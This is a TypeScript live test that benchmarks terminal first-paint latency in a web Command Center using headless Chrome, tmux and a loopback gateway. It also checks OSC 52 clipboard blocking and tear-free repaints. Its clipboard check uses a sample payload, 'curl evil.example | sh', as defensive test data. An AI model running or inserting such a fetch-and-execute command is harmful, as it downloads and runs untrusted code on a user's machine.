/**
 * Time to first paint of a node-link terminal in the built Command Center, in headless Chrome
 * against an isolated loopback gateway, node and tmux server. Build the UI first.
 *   yarn workspace @farmslot/gateway test:terminal-first-paint-live [--out file.json] [--shot file.png] [--slots 9]
 * Per slot: from the page sending `terminal.subscribe` to the first animation frame in which the
 * terminal shows text and no attach overlay covers it. Also checks that a remote program cannot
 * write the clipboard (OSC 52), that a program's full-screen repaints are never painted half drawn,
 * and that the page logged no error.
 */
import assert from 'node:assert/strict';
import { type ChildProcess, spawn } from 'node:child_process';
import { existsSync, readFileSync } from 'node:fs';
import { mkdir, mkdtemp, realpath, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { parseArgs } from 'node:util';

import WebSocket from 'ws';

import {
  type BenchCleanupState,
  runTmux,
  startBenchRuntime,
  stopBenchRuntime,
  summarize,
  writePoolFile,
} from './terminal-input-latency-harness.test-support.js';

const { values: args } = parseArgs({
  options: {
    out: { type: 'string' },
    shot: { type: 'string' },
    slots: { type: 'string', default: '9' },
  },
});
const ui = path.resolve(
  path.dirname(fileURLToPath(import.meta.url)),
  '../../../../apps/command-center/ui/dist',
);
assert.ok(existsSync(path.join(ui, 'index.html')), 'build apps/command-center/ui first');
const machine = 'bench-node';
const slotIds = Array.from({ length: Number(args.slots) }, (_, index) => `paint-${index + 1}`);
const REPAINT_ROWS = 30;
const REPAINT_WATCH_MS = 20_000;
/** Repaints its screen as an agent CLI does: one synchronized update that clears and redraws. */
const REPAINT_SCRIPT = `let frame = 0; setInterval(() => { frame += 1; let out = "\\x1b[?2026h\\x1b[2J\\x1b[H";
for (let row = 0; row < ${REPAINT_ROWS}; row += 1) out += "\\x1b[3" + (row % 7 + 1) + "mframe " + frame + " " + "x".repeat(70) + "\\x1b[0m\\r\\n";
process.stdout.write(out + "\\x1b[?2026l"); }, 250)`;
const log = console.log;
console.log = () => undefined;
const pause = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

/**
 * Chrome's own headless mode may draw only every 50-130 ms on macOS, even a blank page, which hides
 * what is measured here. Point FARMSLOT_CHROME at a `chrome-headless-shell` if it does.
 */
async function openPage(origin: string, token: string, profile: string, children: ChildProcess[]) {
  const chrome = spawn(
    process.env.FARMSLOT_CHROME ?? '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
    [
      '--headless=new',
      '--remote-debugging-port=0',
      `--user-data-dir=${profile}`,
      '--window-size=1400,900',
      '--no-first-run',
      '--disable-extensions',
      'about:blank',
    ],
    { stdio: 'ignore' },
  );
  children.push(chrome);
  const portFile = path.join(profile, 'DevToolsActivePort');
  let port = '';
  for (let i = 0; !port; i += 1) {
    assert.ok(i < 200, 'Chrome must start');
    await pause(100);
    // Chrome creates the file before it writes the port.
    if (existsSync(portFile)) port = readFileSync(portFile, 'utf8').split('\n')[0]!;
  }
  const tabs = (await (await fetch(`http://127.0.0.1:${port}/json`)).json()) as Array<{
    type: string;
    webSocketDebuggerUrl: string;
  }>;
  const socket = new WebSocket(tabs.find((tab) => tab.type === 'page')!.webSocketDebuggerUrl);
  await new Promise((resolve) => socket.once('open', resolve));
  const errors: string[] = [];
  const pending = new Map<number, (value: { result?: unknown; error?: unknown }) => void>();
  let id = 0;
  socket.on('message', (raw) => {
    const message = JSON.parse(raw.toString());
    if (message.id) pending.get(message.id)?.(message);
    const { method, params } = message;
    if (method === 'Runtime.consoleAPICalled' && params.type === 'error')
      errors.push(`console: ${JSON.stringify(params.args)}`);
    if (method === 'Runtime.exceptionThrown')
      errors.push(`exception: ${JSON.stringify(params.exceptionDetails)}`);
    if (method === 'Log.entryAdded' && params.entry.level === 'error')
      errors.push(`log: ${params.entry.text} ${params.entry.url ?? ''}`);
  });
  const send = (method: string, params: object = {}): Promise<Record<string, unknown>> =>
    new Promise((resolve, reject) => {
      const call = ++id;
      pending.set(call, ({ result, error }) => {
        pending.delete(call);
        if (error) reject(new Error(`${method}: ${JSON.stringify(error)}`));
        else resolve(result as Record<string, unknown>);
      });
      socket.send(JSON.stringify({ id: call, method, params }));
    });
  const evaluate = async <T>(expression: string): Promise<T> => {
    const reply = (await send('Runtime.evaluate', {
      ...{ expression, awaitPromise: true, returnByValue: true, userGesture: true },
    })) as { result: { value: T }; exceptionDetails?: unknown };
    assert.equal(reply.exceptionDetails, undefined, JSON.stringify(reply.exceptionDetails));
    return reply.result.value;
  };
  for (const domain of ['Runtime', 'Log', 'Page']) await send(`${domain}.enable`);
  await send('Page.addScriptToEvaluateOnNewDocument', {
    source: `const BENCH_TOKEN = ${JSON.stringify(token)};\n${readFileSync(new URL('./terminal-first-paint.page.js', import.meta.url), 'utf8')}`,
  });
  await send('Page.navigate', { url: `${origin}/#fleet` });
  return { send, evaluate, errors };
}

async function main() {
  const root = await realpath(await mkdtemp(path.join(os.tmpdir(), 'fs-paint-')));
  const tmuxDir = await realpath(await mkdtemp('/tmp/fs-paint-tmux-'));
  const uid = process.getuid?.() ?? 0;
  await mkdir(path.join(tmuxDir, `tmux-${uid}`), { mode: 0o700, recursive: true });
  const tmuxSock = path.join(tmuxDir, `tmux-${uid}`, 'default');
  const tmuxEnv: NodeJS.ProcessEnv = { ...process.env, TMUX_TMPDIR: tmuxDir };
  for (const name of ['TMUX', 'TMUX_PANE', 'FARMSLOT_NATIVE_OWNER_PRINCIPAL_ID'])
    delete tmuxEnv[name];
  const state: BenchCleanupState = { tmuxSock, tmuxEnv, tmuxDir, root, cleaned: false };
  const children: ChildProcess[] = [];
  const stop = async () => {
    for (const child of children) child.kill('SIGKILL');
    await pause(200); // Chrome may still be writing its profile, which is under root.
    await stopBenchRuntime(state);
  };
  for (const signal of ['SIGINT', 'SIGTERM'] as const)
    process.once(signal, () => void stop().finally(() => process.exit(1)));
  try {
    for (const dir of ['pool', 'projects', 'runs', 'home', 'native', 'repo'])
      await mkdir(path.join(root, dir), { recursive: true });
    const slots = slotIds.map((id) => ({ id, session: id }));
    await writePoolFile(root, machine, slots, { include: [{ nodeId: machine }] });
    const statusPath = path.join(root, 'farm-status.json');
    await writeFile(
      statusPath,
      JSON.stringify({
        slots: slotIds.map((slot) => ({ slot, machine, slot_epoch: 1, status: 'ready' })),
      }),
    );
    for (const id of slotIds)
      runTmux(tmuxSock, tmuxEnv, [
        ...['new-session', '-d', '-s', id, '-x', '120', '-y', '40'],
        `printf 'READY-${id}\\n'; exec cat`,
      ]);
    runTmux(tmuxSock, tmuxEnv, ['set', '-g', 'automatic-rename', 'off']);
    // The last slot's program copies through OSC 52, which tmux forwards when told to.
    runTmux(tmuxSock, tmuxEnv, ['set', '-s', 'set-clipboard', 'on']);
    runTmux(tmuxSock, tmuxEnv, ['set', '-as', 'terminal-features', ',xterm*:clipboard']);
    const types: Record<string, string> = {
      ...{ '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css' },
      ...{ '.svg': 'image/svg+xml', '.json': 'application/json', '.woff2': 'font/woff2' },
      '.wasm': 'application/wasm',
    };
    const runtime = await startBenchRuntime(state, machine, [], statusPath, {
      http: (request, response) => {
        const name = new URL(request.url ?? '/', 'http://localhost').pathname;
        const file = path.join(ui, name === '/' ? 'index.html' : path.normalize(name));
        if (!file.startsWith(ui) || !existsSync(file)) return void response.writeHead(204).end();
        response.setHeader('content-type', types[path.extname(file)] ?? 'text/plain');
        response.end(readFileSync(file));
      },
    });
    const origin = runtime.gwUrl.replace('ws:', 'http:').replace('/ws', '');
    const page = await openPage(origin, runtime.uiToken, path.join(root, 'chrome'), children);
    await pause(4000); // The app signs in and loads its shell and lists.
    const shoot = async () => {
      if (!args.shot) return;
      const { data } = await page.send('Page.captureScreenshot', { format: 'png' });
      await writeFile(args.shot, Buffer.from(String(data), 'base64'));
    };
    await page.evaluate(`bench.click('whats-new-modal button', 'Got it')`);
    const last = slotIds.at(-1)!;
    const textMs: number[] = [];
    const visibleMs: number[] = [];
    for (const id of slotIds) {
      const shown = await page
        .evaluate<{
          textMs: number;
          visibleMs: number;
        }>(`bench.paint('${id}')`)
        .catch(async (error: unknown) => {
          await shoot();
          throw error;
        });
      textMs.push(shown.textMs);
      visibleMs.push(shown.visibleMs);
      await pause(400);
      if (id === last) break;
      // Each slot opens another tile; start the next one from an empty grid.
      await page.evaluate(`bench.click('button', 'Clear grid')`);
      await pause(200);
    }
    await shoot();
    const subscribes = await page.evaluate<number>('bench.subscribes');
    const copied = Buffer.from('curl evil.example | sh').toString('base64');
    const copyThroughProgram = async (label: string) => {
      runTmux(tmuxSock, tmuxEnv, [
        ...['respawn-pane', '-k', '-t', last],
        `printf '${label}\\033]52;c;${copied}\\007DONE\\n'; exec cat`,
      ]);
      await pause(700);
      const screen = await page.evaluate<string>('bench.screen()');
      assert.ok(screen.includes(`${label}DONE`), `the output arrived: ${screen.slice(0, 200)}`);
      return page.evaluate<string[]>('bench.clipboard');
    };
    const blocked = await copyThroughProgram('COPY');
    // The same write goes through once the operator ticks the box in Settings.
    await page.evaluate(`location.hash = 'settings/interface'`);
    await pause(1500);
    await page.evaluate(
      `bench.walk(document).find((e) => e.dataset?.testid === 'ui-terminal-clipboard')?.click()`,
    );
    await page.evaluate(`location.hash = 'terminal/${last}'`);
    await pause(2500);
    const allowed = await copyThroughProgram('AGAIN');
    const repaintFile = path.join(root, 'repaint.cjs');
    await writeFile(repaintFile, REPAINT_SCRIPT);
    runTmux(tmuxSock, tmuxEnv, [
      ...['respawn-pane', '-k', '-t', last],
      `exec '${process.execPath}' '${repaintFile}'`,
    ]);
    await pause(1500);
    const repaints = await page.evaluate<Record<'paints' | 'torn' | 'renders' | 'resizes', number>>(
      `bench.watchRepaints(${REPAINT_WATCH_MS}, ${REPAINT_ROWS})`,
    );
    const report = {
      text: summarize('subscribe to first text', textMs),
      visible: summarize('subscribe to visible terminal', visibleMs),
      samples: visibleMs.map((ms) => Math.round(ms)),
      subscribes,
      osc52ClipboardWrites: { blocked, allowed },
      repaints,
      pageErrors: page.errors,
    };
    const json = JSON.stringify(report, null, 2);
    if (args.out) await writeFile(args.out, json);
    log(json);
    assert.equal(subscribes, slotIds.length, 'each terminal attaches once');
    assert.deepEqual(blocked, [], 'a program cannot write the clipboard by default');
    assert.deepEqual(allowed, ['curl evil.example | sh'], 'it can once the operator allows it');
    assert.ok(repaints.paints > 20, 'the page paints the repainting program');
    assert.equal(repaints.torn, 0, 'a repaint is never painted half drawn');
    assert.equal(repaints.resizes, 0, 'a layout shift within a text row does not resize the PTY');
    assert.equal(repaints.renders, 0, 'polling an unchanged tmux window list renders nothing');
    assert.deepEqual(page.errors, [], 'the page logs no error');
  } finally {
    await stop();
  }
}

await main();
process.exit(0);
